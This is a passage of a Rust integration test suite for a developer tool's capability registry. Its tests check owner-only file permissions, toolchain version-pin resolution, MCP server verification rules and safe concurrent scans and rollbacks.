        eprintln!("skip: AlgoGlyph not installed");
        return;
    }
    let cfg = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../share/config.example.yaml");
    std::fs::copy(cfg, fx.home.join("config.yaml")).unwrap();
    scan(&fx);
    let (code, out, err) = sig(&fx, &["dev", "verify", "provider:fakevault"], &[]);
    assert!(code == 0 || code == 10, "{out}{err}");
    let v = json(&out);
    let r = v["results"]
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["id"] == "provider:fakevault")
        .unwrap();
    assert_eq!(r["result"], "failed", "one referenced item is missing: {r}");
    assert!(
        r["method"]
            .as_str()
            .unwrap()
            .contains("1 of 2 referenced item(s) present"),
        "{r}"
    );
    assert!(
        !out.contains("gone.item") || !out.contains("secret"),
        "only identifiers, never values"
    );
}

#[cfg(unix)]
#[test]
fn c15b_registry_files_are_readable_by_their_owner_only() {
    use std::os::unix::fs::PermissionsExt;
    let fx = fixture();
    scan(&fx);
    scan(&fx); // the second scan also writes registry.prev.json
    let d = fx.home.join("dev");
    assert_eq!(
        std::fs::metadata(&d).unwrap().permissions().mode() & 0o777,
        0o700
    );
    for f in [
        "registry.json",
        "registry.prev.json",
        "registry.md",
        "registry.sha256",
        "registry.body.json",
    ] {
        let mode = std::fs::metadata(d.join(f)).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "{f} is {mode:o}");
    }
}

#[test]
fn c14c_a_partial_pin_is_met_by_the_newest_install_under_it_only_where_its_reader_allows() {
    let fx = fixture();
    // p reads `.python-version` (fuzzy: uv, pyenv); q pins the same text in `.tool-versions`
    // (asdf: exact); r pins a version nothing satisfies
    for (repo, file, text) in [
        ("p", ".python-version", "3.12\n"),
        ("q", ".tool-versions", "ruby 3.3\n"),
        ("r", ".python-version", "3.9\n"),
    ] {
        let d = fx.root.join(repo);
        std::fs::create_dir_all(&d).unwrap();
        Command::new("git")
            .args(["init", "-q"])
            .current_dir(&d)
            .status()
            .unwrap();
        write(&d.join(file), text);
    }
    let installs = fx.canaries.parent().unwrap().join("installs");
    for v in [
        "python/3.12.7",
        "python/3.12.10",
        "python/3.120.0",
        "ruby/3.3.6",
        "python/3.9x",
    ] {
        std::fs::create_dir_all(installs.join(v)).unwrap();
    }
    let overlay = fx.home.join("dev/federation.yaml");
    let mut o = std::fs::read_to_string(&overlay).unwrap_or_default();
    o.push_str(&format!("toolchain_installs: ['{}']\n", installs.display()));
    std::fs::write(&overlay, o).unwrap();
    scan(&fx);
    let caps = &registry(&fx)["body"]["capabilities"];
    // the newest 3.12.x by number (3.12.10, not 3.12.7), and never 3.120.0
    let py = &caps["toolchain:python@3.12"];
    assert_eq!(py["status"], "available", "{py}");
    assert!(
        py["evidence"]
            .to_string()
            .contains("3.12.10 installed, satisfies the partial pin 3.12"),
        "{py}"
    );
    // asdf names one exact install: ruby 3.3.6 does not meet `ruby 3.3`
    assert_eq!(caps["toolchain:ruby@3.3"]["status"], "unavailable");
    // `3.9x` is not a release under 3.9
    assert_eq!(caps["toolchain:python@3.9"]["status"], "unavailable");
    // verify applies the same rule (its order comes from AlgoGlyph)
    let algoglyph = std::env::var("HOME")
        .map(|h| Path::new(&h).join(".local/share/algoglyph/current/algoglyph-mcp.mjs"))
        .unwrap();
    if !algoglyph.exists() || Command::new("node").arg("--version").output().is_err() {
        eprintln!("skip: AlgoGlyph not installed");
        return;
    }
    let cfg = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../share/config.example.yaml");
    std::fs::copy(cfg, fx.home.join("config.yaml")).unwrap();
    let (_, out, err) = sig(&fx, &["dev", "verify", "toolchain:python@3.12"], &[]);
    assert!(
        out.contains("python 3.12.10 install directory (pin 3.12)"),
        "{out}{err}"
    );
}

#[test]
fn c14d_an_mcp_server_is_never_verified_by_its_launcher_alone() {
    let fx = fixture();
    let d = fx.root.join("m");
    std::fs::create_dir_all(&d).unwrap();
    Command::new("git")
        .args(["init", "-q"])
        .current_dir(&d)
        .status()
        .unwrap();
    write(
        &d.join(".mcp.json"),
        r#"{"mcpServers": {
            "present": {"command": "sh", "args": ["-c", "true"]},
            "absent": {"command": "sig-no-such-launcher"},
            "remote": {"url": "https://mcp.example.invalid/sse"}}}"#,
    );
    // an older VERIFIED, from a version that trusted the launcher: the scan folds it in
    std::fs::create_dir_all(fx.home.join("dev")).unwrap();
    std::fs::write(
        fx.home.join("dev/verifications.json"),
        r#"{"mcp:present": {"passed": true, "at": "20260101T000000Z", "exit": 0}}"#,
    )
    .unwrap();
    scan(&fx);
    assert_eq!(
        registry(&fx)["body"]["capabilities"]["mcp:present"]["status"],
        "verified"
    );
    let algoglyph = std::env::var("HOME")
        .map(|h| Path::new(&h).join(".local/share/algoglyph/current/algoglyph-mcp.mjs"))
        .unwrap();
    if !algoglyph.exists() || Command::new("node").arg("--version").output().is_err() {
        eprintln!("skip: AlgoGlyph not installed");
        return;
    }
    let cfg = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../share/config.example.yaml");
    std::fs::copy(cfg, fx.home.join("config.yaml")).unwrap();
    let result = |id: &str| {
        let (_, out, err) = sig(&fx, &["dev", "verify", id], &[]);
        let v = json(&out);
        let r = v["results"]
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["id"] == id)
            .cloned();
        (v.clone(), r.unwrap_or_else(|| panic!("{out}{err}")))
    };
    let (v, r) = result("mcp:present");
    assert_eq!(r["result"], "not-verified", "{r}");
    assert_eq!(r["exit"], 12);
    assert_eq!(v["verified"], 0);
    assert_eq!(v["not_verified"], 1);
    assert_eq!(v["outcome"], "completed");
    let (_, r) = result("mcp:remote");
    assert_eq!(r["result"], "not-verified", "{r}");
    let (v, r) = result("mcp:absent");
    assert_eq!(r["result"], "failed", "{r}");
    assert_eq!(r["exit"], 127);
    assert!(r["method"]
        .as_str()
        .unwrap()
        .contains("sig-no-such-launcher"));
    assert_eq!(v["outcome"], "failed");
    let caps = &registry(&fx)["body"]["capabilities"];
    assert_ne!(
        caps["mcp:present"]["status"], "verified",
        "{}",
        caps["mcp:present"]
    );
    assert_ne!(caps["mcp:remote"]["status"], "verified");
}

#[test]
fn c17b_concurrent_scans_and_rollbacks_never_interleave_the_registry() {
    let fx = fixture();
    scan(&fx);
    scan(&fx);
    // many writers at once: scans and rollbacks each rewrite every registry file
    let children: Vec<_> = (0..12)
        .map(|i| {
            Command::new(env!("CARGO_BIN_EXE_sig"))
                .args(if i % 3 == 2 {
                    vec!["dev", "rollback"]
                } else {
                    vec!["dev", "scan"]
                })
                .env("SIG_HOME", &fx.home)
                .env("SIG_DEV_ROOT", &fx.root)
                .env("GIT_CONFIG_GLOBAL", &fx.gitconfig)
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::piped())
                .spawn()
                .unwrap()
        })
        .collect();
    for c in children {
        let o = c.wait_with_output().unwrap();
        assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    }
    // every file belongs to one registry: the checksum holds and the digest reads clean
    let d = fx.home.join("dev");
    let sum = Command::new("shasum")
        .args(["-a", "256", "-c", "registry.sha256"])
        .current_dir(&d)
        .output()
        .unwrap();
    assert!(
        sum.status.success(),
        "{}",
        String::from_utf8_lossy(&sum.stdout)
    );
    let (code, _, err) = sig(&fx, &["dev", "list"], &[]);
    assert_eq!(code, 0, "{err}");
    assert!(!d.join("registry.json.tmp").exists());
}
